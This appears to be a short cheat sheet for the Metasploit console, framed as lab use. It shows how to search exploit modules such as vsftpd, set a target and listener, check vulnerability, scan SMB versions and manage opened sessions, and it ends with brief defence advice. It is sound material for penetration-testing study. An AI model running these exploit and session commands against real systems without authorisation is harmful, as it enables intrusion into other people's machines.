---
description: Find and run exploits in a lab
group: Exploits
aliases: msf, msfconsole
---

## Start it
```bash
msfconsole -q
```
`-q` hides the banner.

## Search for a module
```bash
search type:exploit vsftpd
info 0
```
Run these inside msfconsole. `info` explains a result by its number.

## Set up and run a module
```bash
use 0
show options
set RHOSTS 10.10.10.5
set LHOST tun0
run
```
`RHOSTS` is the target and `LHOST` your own address or network card.

## Check before you exploit
```bash
check
```
Some modules can test if the target is vulnerable without attacking it.

## Scan with an auxiliary module
```bash
use auxiliary/scanner/smb/smb_version
```
Auxiliary modules scan and collect information. Set `RHOSTS` and `run`.

## Work with sessions
```bash
sessions
sessions -i 1
```
Lists open sessions and opens number 1. `background` leaves a session open and returns.

## Use a database for results
```bash
sudo msfdb init
db_nmap -sV 10.10.10.5
```
Run the first command in the terminal and the second in msfconsole. `hosts` and `services` show what was saved.

## Detect and defend
Install updates, as most modules use old, known bugs. Watch for unusual outgoing connections, and use endpoint protection and network separation.
